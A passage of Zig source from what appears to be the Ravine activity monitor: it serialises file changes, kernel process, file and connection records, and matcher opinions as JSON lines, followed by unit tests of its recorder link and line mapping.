    return std.fmt.bufPrint(out, "{s}{s}{s}", .{ dir, sep, name }) catch null;
}

/// The most names of one file a line gives beside its path, and the bytes they take together.
const also_max = 8;
const also_json_max = name_json_max;

/// Whether what `fact` says changed is a file's under each of its names: its bytes, or what its inode says
/// of it. A name it was given or that was removed is no change of what the others name.
fn isShared(fact: *const types.FileFact) bool {
    const what = fact.what;
    const beside = fact.beside;
    return switch (fact.op) {
        .write => true,
        .change => what.size or what.blocks or what.mode or what.mtime or beside.time or beside.owner or beside.attributes,
        .create, .link, .unlink, .rename, .unowned => false,
    };
}

/// Writes `also`: the names file `ino` has beside the one its path is, each a `path` as the line's own is
/// written. One that does not fit whole ends the list, and `names` says how many there are.
fn jwAlso(jw: *std.json.Stringify, o: *observer.Observer, ino: u32) std.Io.Writer.Error!void {
    var it = o.names.named(ino);
    // The one the path of the line is.
    _ = it.next();
    var given: usize = 0;
    var room: usize = also_json_max;
    while (given < also_max) {
        const n = it.next() orelse break;
        var buf: [observer.path_max]u8 = undefined;
        var out: [observer.path_max + 256]u8 = undefined;
        const path = pathIn(&buf, &out, o, n.parent, n.name) orelse break;
        var one: [also_json_max]u8 = undefined;
        const text = alsoOne(&one, path) orelse break;
        if (text.len > room) break;
        room -= text.len;
        if (given == 0) {
            try jw.objectField("also");
            try jw.beginArray();
        }
        given += 1;
        try jw.beginWriteRaw();
        try jw.writer.writeAll(text);
        jw.endWriteRaw();
    }
    if (given > 0) try jw.endArray();
}

/// `path` as an item of `also`; null when it does not fit `out` whole.
fn alsoOne(out: []u8, path: []const u8) ?[]const u8 {
    var w: std.Io.Writer = .fixed(out);
    var jw: std.json.Stringify = .{ .writer = &w };
    const wrote = writeAlsoOne(&jw, path, out.len) catch return null;
    return if (wrote.cut) null else w.buffered();
}

fn writeAlsoOne(jw: *std.json.Stringify, path: []const u8, max: usize) std.Io.Writer.Error!Wrote {
    try jw.beginObject();
    try jw.objectField("path");
    var room = max;
    const wrote = try jwText(jw, path, &room);
    if (wrote.escaped) try jwField(jw, "path_escaped", true);
    try jw.endObject();
    return wrote;
}

/// The fields of a `file_change` line for `fact` of commit `commit`, in `out`.
pub fn fileChange(out: []u8, commit: types.Tid, fact: *const types.FileFact, checksum_unchecked: bool, obs: ?*observer.Observer) ?[]const u8 {
    var path_buf: [observer.path_max]u8 = undefined;
    var path_out: [observer.path_max + 256]u8 = undefined;
    var old_buf: [observer.path_max]u8 = undefined;
    var old_out: [observer.path_max + 256]u8 = undefined;
    const ino: ?u64 = if (fact.file) |f| f.ino else null;
    const new_path = entryPath(&path_buf, &path_out, obs, fact.entry, ino);
    const old_path = if (fact.old) |old| entryPath(&old_buf, &old_out, obs, old, null) else null;
    var w: std.Io.Writer = .fixed(out);
    var jw: std.json.Stringify = .{ .writer = &w };
    const also: Also = if (isShared(fact)) .{ .of = obs, .ino = if (ino) |i| std.math.cast(u32, i) else null } else .{};
    writeFileChange(&jw, commit, fact, checksum_unchecked, new_path, old_path, also) catch return null;
    return w.buffered();
}

fn jwField(jw: *std.json.Stringify, name: []const u8, value: anytype) std.Io.Writer.Error!void {
    try jw.objectField(name);
    try jw.write(value);
}

/// The most bytes of a line one name of the computer's takes, as JSON writes it: two of them, with
/// everything else a line says, fit `line_max`, and so does the longest path the observer gives,
/// unless many of its bytes take several each.
const name_json_max = 7 * 1024;

/// `jwField` for a name of the computer's: any bytes but zero, which JSON holds only when they are
/// UTF-8 (`Text`). What a name reads as and which name it is are two things, and the fields after
/// it keep them apart: two names are the same only when the name and all of these are.
///
/// - `<field>_escaped`: the name is not UTF-8, and is written as `jwText` escapes it. A valid name
///   that spells the same says nothing.
/// - `<field>_cut`: the name was too long, and is cut, as the boundary's `request` line says it of
///   a path; `<field>_bytes` is its whole length and `<field>_digest` its `digestOf`.
fn jwName(jw: *std.json.Stringify, comptime field: []const u8, value: []const u8) std.Io.Writer.Error!void {
    try jw.objectField(field);
    var room: usize = name_json_max;
    const wrote = try jwText(jw, value, &room);
    try jwHow(jw, field, wrote, value);
}

/// The fields after `field` that say how `whole`, its bytes, was written.
fn jwHow(jw: *std.json.Stringify, comptime field: []const u8, wrote: Wrote, whole: []const u8) std.Io.Writer.Error!void {
    if (wrote.escaped) try jwField(jw, field ++ "_escaped", true);
    if (!wrote.cut) return;
    try jwField(jw, field ++ "_cut", true);
    try jwField(jw, field ++ "_bytes", whole.len);
    var hex: [16]u8 = undefined;
    try jwField(jw, field ++ "_digest", digestOf(whole, &hex));
}

/// The first 8 bytes of the SHA-256 of `bytes`, as 16 lowercase hex digits.
fn digestOf(bytes: []const u8, hex: *[16]u8) []const u8 {
    var sum: [std.crypto.hash.sha2.Sha256.digest_length]u8 = undefined;
    std.crypto.hash.sha2.Sha256.hash(bytes, &sum, .{});
    hex.* = std.fmt.bytesToHex(sum[0..8].*, .lower);
    return hex;
}

/// How `jwText` wrote a text: whether it is not UTF-8, and whether its end is missing.
const Wrote = struct { escaped: bool = false, cut: bool = false };

/// Writes `value` as a JSON string of at most `room` bytes between its quotes, which it takes from
/// `room`. A text that is not UTF-8 has each byte that is no part of a
/// character written `\xNN`, and its backslashes `\\`, as the decoders write a program's text:
/// two such texts that differ are written as two.
fn jwText(jw: *std.json.Stringify, value: []const u8, room: *usize) std.Io.Writer.Error!Wrote {
    const whole = std.unicode.utf8ValidateSlice(value);
    // No byte takes more than six.
    if (whole and value.len * 6 <= room.*) {
        // Every line is written in memory: what the string took is what the writer moved by.
        const before = jw.writer.end;
        try jw.write(value);
        room.* -|= jw.writer.end - before;
        return .{};
    }
    try jw.beginWriteRaw();
    defer jw.endWriteRaw();
    try jw.writer.writeByte('"');
    var it: io.printable.Iterator = .{ .bytes = value };
    const fits = while (it.next()) |item| {
        var buf: [16]u8 = undefined;
        var w: std.Io.Writer = .fixed(&buf);
        switch (item) {
            .byte => |b| try w.print("\\\\x{x:0>2}", .{b}),
            .char => |ch| if (!whole and ch.cp == '\\') {
                try w.writeAll("\\\\\\\\");
            } else try std.json.Stringify.encodeJsonStringChars(ch.bytes, jw.options, &w),
        }
        if (w.end > room.*) break false;
        room.* -= w.end;
        try jw.writer.writeAll(w.buffered());
    } else true;
    try jw.writer.writeByte('"');
    return .{ .escaped = !whole, .cut = !fits };
}

/// The file whose other names a line gives, and who knows them; none when either is not there.
const Also = struct { of: ?*observer.Observer = null, ino: ?u32 = null };

fn writeFileChange(jw: *std.json.Stringify, commit: types.Tid, fact: *const types.FileFact, checksum_unchecked: bool, path: ?[]const u8, old_path: ?[]const u8, also: Also) std.Io.Writer.Error!void {
    try jw.beginObject();
    try jwField(jw, "op", @tagName(fact.op));
    if (path) |p| {
        try jwName(jw, "path", p);
    } else if (fact.file) |f| {
        // A file the observer cannot name: its inode stands for its path.
        var b: [32]u8 = undefined;
        try jwField(jw, "path", std.fmt.bufPrint(&b, "<inode {d}>", .{f.ino}) catch "<inode>");
    }
    if (old_path) |p| try jwName(jw, "old_path", p);
    if (fact.links) |n| if (n > 1) try jwField(jw, "names", n);
    if (also.of) |o| if (also.ino) |i| try jwAlso(jw, o, i);
    if (fact.file) |f| {
        try jwField(jw, "ino", f.ino);
        try jwField(jw, "gen", f.gen);
    }
    try jwField(jw, "commit", commit);
    try jwField(jw, "size", fact.size);
    try jwField(jw, "mode", fact.mode);
    try jwField(jw, "metadata", fact.metadata);
    try jwField(jw, "checksum_unchecked", checksum_unchecked);
    if (fact.range_count > 0) {
        try jw.objectField("ranges");
        try jw.beginArray();
        for (fact.blocks()) |rng| {
            try jw.beginObject();
            try jwField(jw, "start", rng.start);
            try jwField(jw, "len", rng.len);
            try jw.endObject();
        }
        try jw.endArray();
    }
    try jw.endObject();
}

/// The fields of a `disk_gap` line: what the disk tap could not see.
pub fn diskGap(out: []u8, g: observer.Gap) ?[]const u8 {
    var w: std.Io.Writer = .fixed(out);
    var jw: std.json.Stringify = .{ .writer = &w };
    writeDiskGap(&jw, g) catch return null;
    return w.buffered();
}

fn writeDiskGap(jw: *std.json.Stringify, g: observer.Gap) std.Io.Writer.Error!void {
    try jw.beginObject();
    try jwField(jw, "reason", @tagName(g.reason));
    try jwField(jw, "block", g.block);
    try jwField(jw, "commit", g.commit);
    try jwField(jw, "ino", g.ino);
    try jw.endObject();
}

// ---------------------------------------------------------------------------------------------
// Lines of Ravine's kernel
// ---------------------------------------------------------------------------------------------

/// A record of the report rings as a line: `process` for a process's life and a touch of one
/// process by another, `file` for what a process did to a file, `connection` for what it sent
/// on the network. Null for a record that says none of these (`kernelKind`), or whose fields do
/// not fit `out`.
pub fn kernelLine(out: []u8, r: *const ring_drain.Record) ?Mapped {
    const kind = kernelKind(r) orelse return null;
    var w: std.Io.Writer = .fixed(out);
    var jw: std.json.Stringify = .{ .writer = &w };
    writeKernel(&jw, kind, r) catch return null;
    return .{ .kind = kind, .fields = w.buffered() };
}

/// The kind of line a record of the report rings makes; null when it makes none (a cgroup, a raw
/// socket, a piece).
fn kernelKind(r: *const ring_drain.Record) ?[]const u8 {
    return switch (r.kind) {
        .fork, .exec, .exit, .ptrace, .memwrite => "process",
        .create, .link, .unlink, .rename, .rename_over, .tmpfile, .setattr, .write, .mmap_write, .mmap_shared, .sync, .blkwrite => "file",
        .connect, .tcp_syn, .udp_send, .egress => "connection",
        .cgroup, .rawsock, .piece => null,
        _ => null,
    };
}

/// `text`, cut at some byte, without the start of a character the cut left at its end.
fn wholeChars(text: []const u8) []const u8 {
    var back: usize = 1;
    while (back <= @min(text.len, 3)) : (back += 1) {
        const b = text[text.len - back];
        if (b & 0xc0 == 0x80) continue;
        const len = std.unicode.utf8ByteSequenceLength(b) catch |err| switch (err) {
            error.Utf8InvalidStartByte => return text,
        };
        return if (len > back) text[0 .. text.len - back] else text;
    }
    return text;
}

fn writeKernel(jw: *std.json.Stringify, kind: []const u8, r: *const ring_drain.Record) std.Io.Writer.Error!void {
    try jw.beginObject();
    try jwField(jw, "op", @tagName(r.kind));
    try jwField(jw, "pid", r.pid);
    try jwField(jw, "pser", r.pser);
    try jwField(jw, "thread", r.flags & ring_drain.f_thread != 0);
    if (std.mem.eql(u8, kind, "process")) {
        switch (r.kind) {
            // The kernel writes the parent's serial in `tid` and the child's in `pser`.
            .fork => try jwField(jw, "parent", r.tid),
            .exec => {
                // The kernel keeps the first bytes of a long list, and none it could not read, and says
                // how long the whole was. A piece out of place ends the text there.
                const cut = r.flags & (ring_drain.f_trunc | ring_drain.f_fault) != 0 or !r.text_whole;
                const text = if (cut) wholeChars(r.text) else r.text;
                try jw.objectField("argv");
                try jw.beginArray();
                // A NUL ends each argument, the last too.
                var parts = std.mem.splitScalar(u8, if (std.mem.endsWith(u8, text, "\x00")) text[0 .. text.len - 1] else text, 0);
                var room: usize = 2 * name_json_max;
                var wrote: Wrote = .{};
                if (!cut or text.len > 0) while (parts.next()) |a| {
                    // The quotes and the comma of each count too: a program may have thousands.
                    wrote.cut = room < 3;
                    if (wrote.cut) break;
                    room -= 3;
                    const one = try jwText(jw, a, &room);
                    wrote.escaped = wrote.escaped or one.escaped;
                    wrote.cut = one.cut;
                    if (wrote.cut) break;
                };
                try jw.endArray();
                if (cut) {
                    if (wrote.escaped) try jwField(jw, "argv_escaped", true);
                    try jwField(jw, "argv_cut", true);
                    // With no digest: two commands that start the same would have the same one.
                    const all = r.aux >> 32;
                    if (all > text.len) try jwField(jw, "argv_bytes", all);
                } else {
                    try jwHow(jw, "argv", wrote, r.text);
                    // Nothing says which of them was escaped: the digest tells two such lists apart.
                    if (wrote.escaped and !wrote.cut) {
                        var hex: [16]u8 = undefined;
                        try jwField(jw, "argv_digest", digestOf(r.text, &hex));
                    }
                }
            },
            .exit => try jwField(jw, "exit_code", r.aux32),
            .ptrace, .memwrite => try jwField(jw, "target", r.tid),
            else => {},
        }
    } else if (std.mem.eql(u8, kind, "file")) {
        try jwField(jw, "dev", r.dev);
        try jwField(jw, "ino", r.ino);
        try jwField(jw, "gen", r.gen);
        try jwField(jw, "sync_tid", r.tid);
        try jwField(jw, "aux", r.aux);
        switch (r.kind) {
            .rename => if (ring_matcher.renameOf(r.text, r.text_whole)) |parts| {
                try jwName(jw, "name", parts.new.slice());
                try jwName(jw, "old_name", parts.old.slice());
                try jwField(jw, "old_dir", parts.old_dir);
            },
            else => if (r.text.len > 0) {
                try jwName(jw, "name", if (r.text_whole) r.text else wholeChars(r.text));
                if (!r.text_whole) try jwField(jw, "name_cut", true);
            },
        }
    } else {
        var b: [64]u8 = undefined;
        const v6 = r.flags & ring_drain.f_v6 != 0;
        switch (r.kind) {
            .connect => {
                const dst = if (v6) ring_matcher.v6Of(r.ino, r.aux) else ring_matcher.v4Of(@truncate(r.ino));
                try jwField(jw, "dst", ipText(&b, dst));
                try jwField(jw, "dport", r.aux32 & 0xffff);
            },
            else => {
                try jwField(jw, "sport", r.gen & 0xffff);
                try jwField(jw, "dport", r.gen >> 16);
                if (v6) {
                    try jwField(jw, "dst", ipText(&b, ring_matcher.v6Of(r.ino, r.aux)));
                } else {
                    try jwField(jw, "src", ipText(&b, ring_matcher.v4Of(@truncate(r.ino))));
                    var b2: [64]u8 = undefined;
                    try jwField(jw, "dst", ipText(&b2, ring_matcher.v4Of(@truncate(r.ino >> 32))));
                }
            },
        }
    }
    try jw.endObject();
}

/// An address as text: dotted for an IPv4 one mapped into IPv6, else its 16 bytes in hex.
fn ipText(buf: *[64]u8, a: u128) []const u8 {
    if (a >> 32 == 0xffff) {
        const v: u32 = @truncate(a);
        return std.fmt.bufPrint(buf, "{d}.{d}.{d}.{d}", .{ v >> 24, (v >> 16) & 0xff, (v >> 8) & 0xff, v & 0xff }) catch "";
    }
    return std.fmt.bufPrint(buf, "{x:0>32}", .{a}) catch "";
}

// ---------------------------------------------------------------------------------------------
// Opinions
// ---------------------------------------------------------------------------------------------

/// The matcher's opinions of facts and reports, appended to `{computer}/opinions.jsonl` as it
/// decides them, one line each, written once (`opinion-stored-apart`, `reports-matched-to-facts`).
pub const Opinions = struct {
    fd: Fd,
    process: u64,

    /// The most one append writes, and so the most that is taken back when it fails or its helper
    /// dies at it. The engine remembers no place of the file nearer to its end than its own
    /// `OpinionPlaces.apart`, which is no less than this.
    pub const append_max = 8 * 1024;

    pub fn open(dir: []const u8, process: u64) error{ NameTooLong, OpenFailed }!Opinions {
        var buf: sys.PathBuf = undefined;
        const p = sys.pathZ(&buf, "{s}/opinions.jsonl", .{dir}) catch return error.NameTooLong;
        const fd = c.open(p.ptr, .{ .ACCMODE = .RDWR, .CREAT = true, .APPEND = true, .CLOEXEC = true }, @as(c.mode_t, 0o600));
        if (fd < 0) return error.OpenFailed;
        cutTornLine(fd);
        return .{ .fd = fd, .process = process };
    }

    /// Takes off what follows the last whole line: a helper before this one ended, or the Mac lost
    /// power, while it wrote. The next line would start inside it, and neither could be read.
    fn cutTornLine(fd: Fd) void {
        var end: u64 = @intCast(@max(c.lseek(fd, 0, c.SEEK.END), 0));
        const size = end;
        var buf: [4096]u8 = undefined;
        while (end > 0) {
            const from = end -| buf.len;
            const n = sys.preadFull(fd, buf[0..@intCast(end - from)], from) catch return;
            if (n != end - from) return;
            if (std.mem.findScalarLast(u8, buf[0..n], '\n')) |nl| {
                end = from + nl + 1;
                break;
            }
            end = from;
        }
        if (end < size) sys.truncate(fd, end) catch |err| switch (err) {
            // It stays as it was: a line the engine cannot read.
            error.WriteFailed => {},
        };
    }

    pub fn close(o: *Opinions) void {
        if (o.fd >= 0) sys.close(o.fd);
        o.fd = -1;
    }

    /// Appends every opinion `m` wrote since the last call, some lines at a time, then has it let
    /// go of what is settled. Lines that could not be appended stay with the matcher for the next
    /// call. `link` says what each line is called in the record as its opinion is written: the
    /// matcher lets go of no fact or report before that.
    pub fn catchUp(o: *Opinions, m: *matcher_mod.Matcher, link: ?*Link) void {
        var buf: [append_max]u8 = undefined;
        var len: usize = 0;
        var at = m.untaken();
        while (true) {
            var past = at;
            const said = m.next(&past);
            // A line the record dropped is a gap there, and there is none to hold an opinion against:
            // so what is written here is bounded by what bounds the record.
            if (said) |s| if (link != null and lineOf(s) == 0) {
                at = past;
                continue;
            };
            if (said) |s| if (o.line(buf[len..], s, link)) |text| {
                len += text.len;
                at = past;
                continue;
            };
            if (len > 0 and !appendLine(o.fd, buf[0..len])) break;
            m.took(at);
            if (said == null or len == 0) break;
            len = 0;
        }
        // Refused only for a count the matcher never opened, which none of its own is.
        m.letGo() catch |err| switch (err) {
            error.TooMany, error.UnknownCount, error.AlreadyDecided, error.TooLong, error.RingNotDrained, error.DiskNotDelivered => {},
        };
    }

    fn lineOf(said: matcher_mod.Said) u64 {
        return switch (said) {
            .fact => |f| f.line,
            .report => |r| r.line,
        };
    }

    /// An index past 32 bits goes on from 0: readers take 32, and the line names the fact.
    fn line(o: *const Opinions, buf: []u8, said: matcher_mod.Said, link: ?*Link) ?[]const u8 {
        return switch (said) {
            .fact => |f| {
                const s: Stream = if (f.disk) .disk_tap else .boundary;
                return opinionLine(buf, o.process, @truncate(f.index), if (link) |l| l.lineOf(s, f.line) else .{ .count = null, .n = f.line }, s, f.opinion);
            },
            .report => |r| {
                // A helper with no record names the report by the matcher's count and number, which
                // name no line of the record.
                const at: ?Numbered.Line = if (link) |l| l.lineOf(.kernel_ring, r.line) else .{ .count = r.count, .n = r.n };
                const recorded = link != null and if (at) |a| a.count != null else false;
                return reportOpinionLine(buf, o.process, @truncate(r.index), at, recorded, r.opinion);
            },
        };
    }
};

fn appendLine(fd: Fd, bytes: []const u8) bool {
    return appendLineWith(fd, bytes, sys.writeAll);
}

/// Appends whole lines: a write that fails part way is cut back off, so the next line never
/// starts inside one.
fn appendLineWith(fd: Fd, bytes: []const u8, write_fn: *const fn (Fd, []const u8) sys.WriteError!void) bool {
    const pos = c.lseek(fd, 0, c.SEEK.END);
    write_fn(fd, bytes) catch |err| switch (err) {
        error.WriteFailed => {
            if (pos >= 0) sys.truncate(fd, @intCast(pos)) catch |terr| switch (terr) {
                error.WriteFailed => {},
            };
            return false;
        },
    };
    return true;
}

/// The opinion of fact `index`. `line` null: the record has no number for its line, and `fact_line`
/// is 0, which is no line's, since a reader older than this takes no opinion without the field.
/// `source` is whose line it is: each source numbers its own.
pub fn opinionLine(buf: []u8, process: u64, index: u32, line: ?Numbered.Line, source: Stream, opinion: types.FactOpinion) ?[]const u8 {
    var w: std.Io.Writer = .fixed(buf);
    var jw: std.json.Stringify = .{ .writer = &w };
    writeOpinion(&jw, process, index, line, source, opinion) catch return null;
    w.writeByte('\n') catch return null;
    return w.buffered();
}

/// The opinion of report `index`: `report_n` is the number of its line in the record, in the count
/// `report_count`, and both are 0 when the record has no number for it. `recorded`: they are the
/// record's, and `report_source` says whose lines they number; without it they name no line.
pub fn reportOpinionLine(buf: []u8, process: u64, index: u32, line: ?Numbered.Line, recorded: bool, opinion: types.ReportOpinion) ?[]const u8 {
    var w: std.Io.Writer = .fixed(buf);
    var jw: std.json.Stringify = .{ .writer = &w };
    writeReportOpinion(&jw, process, index, line, recorded, opinion) catch return null;
    w.writeByte('\n') catch return null;
    return w.buffered();
}

fn beginOpinionHeader(jw: *std.json.Stringify, process: u64) std.Io.Writer.Error!void {
    try jw.beginObject();
    try jwField(jw, "classifier", "matcher");
    try jwField(jw, "version", 1);
    try jwField(jw, "process", process);
}

fn writeOpinion(jw: *std.json.Stringify, process: u64, index: u32, line: ?Numbered.Line, source: Stream, opinion: types.FactOpinion) std.Io.Writer.Error!void {
    try beginOpinionHeader(jw, process);
    try jwField(jw, "fact_index", index);
    try jwField(jw, "fact_line", if (line) |l| l.n else 0);
    // The recorder's count the number is of. Without it, the number is of the first count of the
    // process, which had no name yet: a number of a count lost since is never read as a later one's.
    if (line) |l| if (l.count) |count| try jwField(jw, "fact_count", count);
    try jwField(jw, "fact_source", @tagName(source));
    try jw.objectField("opinion");
    switch (opinion) {
        .matched => |run| {
            try jw.beginObject();
            try jwField(jw, "matched", run);
            try jw.endObject();
        },
        .unattributed => |why| {
            try jw.beginObject();
            try jwField(jw, "unattributed", @tagName(why));
            try jw.endObject();
        },
        .unverified_touched => try jw.write("unverified_touched"),
    }
    try jw.endObject();
}

fn writeReportOpinion(jw: *std.json.Stringify, process: u64, index: u32, line: ?Numbered.Line, recorded: bool, opinion: types.ReportOpinion) std.Io.Writer.Error!void {
    try beginOpinionHeader(jw, process);
    try jwField(jw, "target", "report");
    try jwField(jw, "report_index", index);
    try jwField(jw, "report_count", if (line) |l| l.count orelse 0 else 0);
    try jwField(jw, "report_n", if (line) |l| l.n else 0);
    if (recorded) try jwField(jw, "report_source", @tagName(Stream.kernel_ring));
    try jw.objectField("opinion");
    switch (opinion) {
        .matched => try jw.write("matched"),
        .mismatch => try jw.write("mismatch"),
        .none => |why| {
            try jw.beginObject();
            try jwField(jw, "unverified", @tagName(why));
            try jw.endObject();
        },
    }
    try jw.endObject();
}

// ---------------------------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------------------------

const testing = std.testing;

fn mapped(text: []const u8, out: []u8, kind_buf: *[64]u8) !Mapped {
    var scratch: [16 * 1024]u8 = undefined;
    return boundaryLine(&scratch, out, kind_buf, text) orelse error.TestUnexpectedResult;
}

test "a link whose socket is full waits for room, never for a heartbeat it could not send" {
    const l = try Link.create(testing.allocator, "/nowhere", 7, .{ .heartbeat_ms = 1000 });
    defer l.destroy();
    var ends: [2]Fd = undefined;
    try testing.expectEqual(@as(c_int, 0), c.socketpair(c.AF.UNIX, c.SOCK.STREAM, 0, &ends));
    defer sys.close(ends[1]);
    try socket.setNonBlocking(ends[0]);
    l.fd = ends[0];
    for (&l.streams) |*s| {
        s.welcomed = true;
        s.count = 1;
        s.hello_owed = false;
    }
    const second = 1000 * std.time.ns_per_ms;
    try testing.expectEqual(@as(i32, 1001), l.waitMs(0));
    // The recorder reads nothing: lines go out until the socket takes no more.
    const line = "{\"x\":\"" ++ @as([8000]u8, @splat('y')) ++ "\"}";
    while (l.out.pos == l.out.len) {
        l.put(.boundary, "request", line);
        l.pump(0, false);
    }
    // Its heartbeats are long due, and still nothing can leave: only the socket ends the wait.
    try testing.expectEqual(@as(i32, -1), l.waitMs(60 * second));
}

test "an opinion names its fact's line in the count the line is in, and none of a count that was lost" {
    var td = try daemon.lock.TestDir.make();
    defer td.remove();
    const l = try Link.create(testing.allocator, "/nowhere", 7, .{});
    defer l.destroy();
    const s = &l.streams[indexOf(.disk_tap)];
    const fact: observer.Event = .{ .fact = .{ .commit = 1, .fact = .{ .op = .write }, .checksum_unchecked = false } };
    const T = struct {
        fn say(link: *Link, what: @FieldType(Reply, "what")) void {
            link.streams[indexOf(.disk_tap)].answer(.{ .stream = .disk_tap, .what = what }, link.process);
        }
    };
    // Before the recorder is there, a number is the first count's.
    var places: [12]u64 = undefined;
    for (places[0..11]) |*p| p.* = l.diskEvent(fact, null);
    try testing.expectEqual(@as(?Numbered.Line, .{ .count = null, .n = 11 }), l.diskLine(places[10]));
    // It takes ten lines, and then holds the count no more.
    T.say(l, .{ .welcome = .{ .count = 3, .last_held = 0, .process = l.process } });
    T.say(l, .{ .ack = .{ .count = 3, .last = 10 } });
    try testing.expectEqual(@as(?Numbered.Line, .{ .count = 3, .n = 11 }), l.diskLine(places[10]));
    T.say(l, .{ .stale = .{ .count = 3 } });
    // The eleventh is line 1 of a count that has no name yet; the tenth is the lost count's.
    try testing.expectEqual(@as(?Numbered.Line, null), l.diskLine(places[10]));
    places[11] = l.diskEvent(fact, null);
    T.say(l, .{ .welcome = .{ .count = 4, .last_held = 0, .process = l.process } });
    try testing.expectEqual(@as(u64, 1), s.at(0).n);

    const m = try testing.allocator.create(matcher_mod.Matcher);
    defer testing.allocator.destroy(m);
    try m.init(1, 0, 7);
    const c0 = m.count();
    var facts: [3]types.FileFact = undefined;
    for (&facts, 0..) |*f, i| f.* = .{ .op = .create, .file = .{ .dev = 1, .ino = 100 + i, .gen = 1 }, .entry = .{ .parent = 2, .name = try .of("f") } };
    try m.commit(c0, 1, 10, 50, &facts);
    for (places[9..12], m.facts[0..3]) |p, *f| f.line = p;
    try m.delivered(c0, 1);
    try m.drained(c0, 10);
    _ = try m.decide();
    try m.finish();
    var op = try Opinions.open(td.path(), 77);
    defer op.close();
    // The file cannot be written for a while: the facts wait with the matcher until their opinions
    // are, and are named as the record names them then.
    const fd = op.fd;
    op.fd = -1;
    op.catchUp(m, l);
    op.fd = fd;
    op.catchUp(m, l);
    var pb: sys.PathBuf = undefined;
    const text = try sys.readFileAlloc(testing.allocator, try sys.pathZ(&pb, "{s}/opinions.jsonl", .{td.path()}), 16384);
    defer testing.allocator.free(text);
    try testing.expect(std.mem.indexOf(u8, text, "\"fact_index\":0,\"fact_line\":0,\"fact_source\"") != null);
    try testing.expect(std.mem.indexOf(u8, text, "\"fact_index\":1,\"fact_line\":1,\"fact_count\":4,") != null);
    try testing.expect(std.mem.indexOf(u8, text, "\"fact_index\":2,\"fact_line\":2,\"fact_count\":4,") != null);
}

test "a stop tries again a recorder that is back in time, and never says a last gap twice" {
    var td = try daemon.lock.TestDir.make();
    defer sys.removeTree(testing.allocator, td.path(), 3) catch |err| std.debug.print("left behind: {t}\n", .{err});
    var rb: sys.PathBuf = undefined;
    try sys.mkdirPrivate(try sys.pathZ(&rb, "{s}/run", .{td.path()}));
    const l = try Link.create(testing.allocator, td.path(), 7, .{});
    defer l.destroy();
    const s = &l.streams[indexOf(.disk_tap)];
    s.put("file_change", "{}");
    // The last numbers are of lines that found no room.
    s.skip(5);
    s.answer(.{ .stream = .disk_tap, .what = .{ .welcome = .{ .count = 4, .last_held = 0, .process = l.process } } }, l.process);
    // The link was there, its lines were taken and the end was sent, and then the recorder left.
    l.connects = 1;
    l.fill(s, .disk_tap, 1, true);
    s.answer(.{ .stream = .disk_tap, .what = .{ .ack = .{ .count = 4, .last = 1 } } }, l.process);
    try testing.expect(s.end_sent and !s.ended);
    const Stop = struct {
        fn run(link: *Link, over: *std.atomic.Value(bool)) void {
            link.finish();
            over.store(true, .release);
        }
    };
    var over: std.atomic.Value(bool) = .init(false);
    const stop = try std.Thread.spawn(.{}, Stop.run, .{ l, &over });
    defer stop.join();
    // It finds nobody first, for as long as a few tries take.
    sys.sleepMs(120);
    const listener = try socket.listen(l.path());
    defer sys.close(listener);
    try testing.expect(try socket.pollReadable(listener, 5000));
    const conn = try socket.acceptNext(listener) orelse return error.TestUnexpectedResult;
    defer sys.close(conn);
    socket.setTimeouts(conn, 5000);
    // Its hello asks for count 4, which the end closed: stale.
    var hello: [envelope_size + 21]u8 = undefined;
    try testing.expectEqual(hello.len, try socket.recvFull(conn, &hello));
    try testing.expectEqual(@as(u8, 1), hello[envelope_size]);
    try testing.expectEqual(@as(u64, 4), std.mem.readInt(u64, hello[hello.len - 8 ..], .little));
    var stale: [reply_size]u8 = @splat(0);
    std.mem.writeInt(u32, stale[0..4], reply_body_size, .little);
    std.mem.writeInt(u64, stale[4..12], 7, .little);
    stale[12..14].* = originOf(.disk_tap);
    stale[14] = 4;
    std.mem.writeInt(u64, stale[15..23], 4, .little);
    try sys.writeAll(conn, &stale);
    // The count is over: no other is asked for, and the stop ends.
    var more: [1]u8 = undefined;
    socket.setTimeouts(conn, 1000);
    while (!over.load(.acquire)) {
        if (try socket.pollReadable(conn, 10)) try testing.expectEqual(@as(?usize, 0), try socket.recvSome(conn, &more));
    }
    try testing.expectEqual(@as(?u64, 4), s.count);
}

test "a link lost after a count's end was sent ends the count again on the next one" {
    const l = try Link.create(testing.allocator, "/nowhere", 7, .{});
    defer l.destroy();
    const s = &l.streams[indexOf(.kernel_ring)];
    s.put("file", "{}");
    s.answer(.{ .stream = .kernel_ring, .what = .{ .welcome = .{ .count = 4, .last_held = 0, .process = l.process } } }, l.process);
    l.fill(s, .kernel_ring, 1, true);
    try testing.expect(s.end_sent and !s.ended);
    // The recorder is gone before it says the count ended, and comes back with what it holds.
    l.disconnect();
    l.owed();
    l.fill(s, .kernel_ring, 2, true);
    s.answer(.{ .stream = .kernel_ring, .what = .{ .welcome = .{ .count = 4, .last_held = 1, .process = l.process } } }, l.process);
    l.out.len = 0;
    l.fill(s, .kernel_ring, 3, true);
    // The end, with the last number: a frame of kind 4.
    try testing.expectEqual(@as(usize, envelope_size + 17), l.out.len);
    try testing.expectEqual(@as(u8, 4), l.out.buf[envelope_size]);
}

test "the boundary's lines read as the record's kinds, with no field every line carries" {
    var out: [1024]u8 = undefined;
    var kb: [64]u8 = undefined;
    var m = try mapped("{\"t\":5,\"computer\":\"00aa\",\"kind\":\"connection\",\"id\":1,\"host\":\"pypi.org\",\"address\":\"1.2.3.4:443\",\"way\":\"passed\",\"ech\":false,\"sent\":10,\"received\":20}\n", &out, &kb);
    try testing.expectEqualStrings("host_reached", m.kind);
    try testing.expectEqualStrings("{\"id\":1,\"host\":\"pypi.org\",\"address\":\"1.2.3.4:443\",\"way\":\"passed\",\"ech\":false,\"bytes_out\":10,\"bytes_in\":20}", m.fields);
    m = try mapped("{\"t\":5,\"computer\":\"00aa\",\"kind\":\"connection\",\"id\":2,\"host\":\"evil.example\",\"way\":\"refused\",\"why\":\"not-allowed\"}", &out, &kb);
    try testing.expectEqualStrings("host_reached", m.kind);
    try testing.expectEqualStrings("{\"id\":2,\"host\":\"evil.example\",\"way\":\"refused\",\"why\":\"not-allowed\",\"denied\":true}", m.fields);
    m = try mapped("{\"t\":5,\"computer\":\"00aa\",\"kind\":\"closed\",\"id\":1,\"host\":\"pypi.org\",\"requests\":3,\"sent\":10,\"received\":20}", &out, &kb);
    try testing.expectEqualStrings("host_reached", m.kind);
